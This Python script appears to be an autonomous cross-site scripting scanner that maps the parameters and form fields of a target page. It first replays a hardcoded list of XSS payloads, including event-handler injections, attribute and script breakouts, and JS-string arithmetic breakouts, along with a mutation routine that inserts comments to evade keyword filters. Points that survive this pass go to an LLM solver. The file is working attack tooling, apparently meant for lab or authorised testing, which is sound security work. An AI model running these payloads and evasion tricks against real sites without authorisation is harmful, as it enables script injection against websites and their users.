#!/usr/bin/env python3
"""
xss_coordinator.py — autonomous XSS assessment, XBOW architecture.

Phases (mirrors idor/coordinator.py):
  1. DISCOVERY   enumerate injectable surface: URL params + form inputs
  2. OBJECTIVES  one narrow objective per injection point
  3. SOLVE       fresh LLM solver per objective, bounded iterations;
                 deterministic tools do the lifting, independent
                 zero-LLM validator gates every claim
  4. REPORT      only validator-confirmed findings

Usage:
  python3 xss_coordinator.py --url 'http://lab:5050/search?q=x' \
      --llm-url http://10.40.14.68:30400/v1 --llm-model deepseek-v4.1-flash
"""

import argparse
import json
import re
import sys
import os
import time
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(_HERE, "..", "broken_access_control", "idor"))
from llm_client import LLMClient  # noqa: E402
from xss_solver import XssSolver  # noqa: E402


def discover_surface(url: str, timeout: int = 15) -> dict:
    """Deterministic surface map: URL params + form input fields."""
    req = urllib.request.Request(url, headers={"User-Agent": "xss-coord/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read().decode("utf-8", errors="replace")
    except Exception as e:
        return {"url_params": [], "form_fields": [], "error": str(e)}

    parts = urllib.parse.urlsplit(url)
    url_params = [k for k, _ in urllib.parse.parse_qsl(parts.query, keep_blank_values=True)]
    fields = set()
    for form in re.findall(r"<form[^>]*>(.*?)</form>", body, re.S | re.I):
        for m in re.finditer(r'<(?:input|textarea|select)[^>]*name=["\']?([^"\'>\s]+)', form, re.I):
            fields.add(m.group(1))
    return {"url_params": url_params, "form_fields": sorted(fields)}


def build_objectives(url: str, surface: dict) -> list[dict]:
    params = surface["url_params"] or surface["form_fields"][:4]
    return [{"kind": "xss", "url": url, "param": p} for p in params]


import xss_validator  # noqa: E402

# Canonical context-covering candidates for the deterministic pre-pass.
# Cheap: each is one validator replay, zero LLM tokens.
DET_PASS_PAYLOADS = [
    "<svg onload=alert(1)>",
    "<img src=x onerror=alert(1)>",
    '" autofocus onfocus=alert(1) x="',
    "';alert(1);//",
    "</script><svg onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
]
# Keyword-strip evasion: mechanically insert /**/ (a JS comment the engine
# ignores but that breaks naive keyword filters) into executable keywords.
def mutate_comment_insertion(payloads):
    out = []
    for p in payloads:
        for kw in ("alert", "script", "onerror", "onload"):
            if kw in p:
                mid = len(kw) // 2
                out.append(p.replace(kw, kw[:mid] + "/**/" + kw[mid:]))
                out.append(p.replace(kw, kw + "/**/"))
    return out

DET_PASS_PAYLOADS = DET_PASS_PAYLOADS + mutate_comment_insertion(DET_PASS_PAYLOADS)
# JS-string breakout via arithmetic operators — no semicolons/comments needed:
# '*EXPR*' closes the string, evaluates EXPR, reopens. Also covers the
# keyword-split variant al/**/ert for naive keyword-stripping filters.
DET_PASS_PAYLOADS += [
    "'*alert(1)*'",
    "'+alert(1)+'",
    "'*al/**/ert(1)*'",
    "'+al/**/ert(1)+'",
    "'-al/**/ert(1)-'",
    '"*al/**/ert(1)*"',
    '"+al/**/ert(1)+"',
]


def deterministic_pass(obj: dict) -> dict:
    """Zero-LLM pre-pass: probe reflection, then replay canonical payloads
    through the independent validator. Returns confirmed evidence or the
    reflection knowledge that seeds the LLM escalation."""
    import secrets
    param, url = obj["param"], obj["url"]
    marker = f"detp{secrets.token_hex(3)}<>\"'"
    probe = xss_validator._inject(url, param, marker)
    knowledge = {"param": param, "reflected": False, "context": ""}
    try:
        status, body = xss_validator._fetch(probe)
        idx = body.find(marker)
        if idx != -1:
            knowledge["reflected"] = True
            knowledge["context"] = body[max(0, idx - 100): idx].strip()[-100:]
    except Exception as e:
        knowledge["error"] = str(e)
        return {"confirmed": None, "knowledge": knowledge}

    if not knowledge["reflected"]:
        return {"confirmed": None, "knowledge": knowledge}

    attempts = []
    for payload in DET_PASS_PAYLOADS:
        ev = {"url": url, "param": param, "payload": payload}
        verdict = xss_validator.validate_xss(ev)
        attempts.append({"payload": payload, "outcome": verdict["verdict"],
                         "detail": verdict["reason"]})
        knowledge["attempts"] = attempts
        if verdict["verdict"] == "confirmed":
            return {"confirmed": {**ev, "proof_level": verdict["level"] + " (det-pass)",
                                  "reason": verdict["reason"], "poc": verdict.get("poc_url")},
                    "knowledge": knowledge}
    knowledge["note"] = "reflected verbatim but canonical payloads neutralized — filter active"
    return {"confirmed": None, "knowledge": knowledge}


def solve_objective(obj: dict, llm: LLMClient, base_host: str) -> dict:
    solver = XssSolver(obj, llm, obj["url"], allow_hosts={base_host})
    res = solver.run()
    return {
        "objective": f"{obj['url']} [param={obj['param']}]",
        "kind": obj["kind"],
        "status": res.status,
        "iterations": res.iterations,
        "evidence": res.evidence,
        "solver": "llm",
        "attempts": res.attempts,
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="Page URL (with or without query params)")
    ap.add_argument("--llm-url", default="http://localhost:11434/v1")
    ap.add_argument("--llm-model", default="qwen3:8b")
    ap.add_argument("--max-objectives", type=int, default=4)
    ap.add_argument("--out", default="xss_coordinator_report.json")
    args = ap.parse_args()

    base_host = urllib.parse.urlsplit(args.url).hostname
    llm = LLMClient(args.llm_url, args.llm_model)
    print("=" * 72)
    print("XSS COORDINATOR — autonomous assessment")
    print(f"url={args.url}  model={args.llm_model}")
    print("=" * 72)

    llm_up = llm.available()
    if not llm_up:
        print("!! LLM backend unreachable — deterministic pass only, no escalation")

    print("\n[1/4] DISCOVERY — mapping injectable surface ...")
    surface = discover_surface(args.url)
    print(f"      url_params={surface['url_params']}  form_fields={surface['form_fields']}")

    objectives = build_objectives(args.url, surface)[: args.max_objectives]
    print(f"\n[2/4] OBJECTIVES — {len(objectives)} injection point(s)")
    for o in objectives:
        print(f"       {o['kind']}  param={o['param']}")

    if not objectives:
        print("\n      no injectable surface found — nothing to solve")
        json.dump({"target": args.url, "solvers": [], "confirmed_findings": []},
                  open(args.out, "w"), indent=2)
        sys.exit(0)

    print("\n[3/4] SOLVE — deterministic pre-pass first, LLM only on exhaustion ...")
    t0 = time.time()
    results = []
    need_llm = []
    for o in objectives:
        det = deterministic_pass(o)
        label = f"{o['url']} [param={o['param']}]"
        if det["confirmed"]:
            results.append({"objective": label, "kind": o["kind"], "status": "confirmed",
                            "iterations": 0, "evidence": det["confirmed"], "solver": "deterministic",
                            "attempts": det["knowledge"].get("attempts", [])})
            print(f"🚨 {label}  → confirmed (deterministic, 0 LLM tokens)")
        else:
            o["seed_knowledge"] = json.dumps(det["knowledge"])
            need_llm.append(o)
            print(f"   {label}  → pre-pass inconclusive — escalating to LLM")

    if need_llm and llm_up:
        with ThreadPoolExecutor(max_workers=min(4, len(need_llm))) as pool:
            futs = {pool.submit(solve_objective, o, llm, base_host): o for o in need_llm}
            for fut in as_completed(futs):
                r = fut.result()
                results.append(r)
                mark = "🚨" if r["status"] == "confirmed" else "  "
                print(f"{mark} {r['objective']}  → {r['status']} ({r['iterations']} iter, llm)")

    print("\n      —— attempts (VVM-style) ——")
    for r in results:
        for a in (r.get("attempts") or [])[:12]:
            tag = "[V]" if a.get("outcome") in ("confirmed", "verbatim") else "[R]"
            detail = a.get("detail") or a.get("outcome", "")
            print(f"      {tag} {a.get('payload','')[:70]}  — {detail[:70]}")

    confirmed = [r["evidence"] for r in results if r["status"] == "confirmed" and r["evidence"]]
    report = {
        "target": args.url,
        "elapsed_s": round(time.time() - t0, 1),
        "solvers": [{k: v for k, v in r.items() if k != "evidence"} for r in results],
        "confirmed_findings": confirmed,
    }
    with open(args.out, "w") as f:
        json.dump(report, f, indent=2)

    print(f"\n[4/4] REPORT — {round(time.time() - t0, 1)}s elapsed")
    if confirmed:
        print(f"🚨 {len(confirmed)} VALIDATOR-CONFIRMED finding(s):")
        for c in confirmed:
            print(f"   [{c['proof_level']}] {c['param']} :: {c['reason']}")
    else:
        print("no validator-confirmed findings")
    print(f"report → {args.out}")


if __name__ == "__main__":
    main()
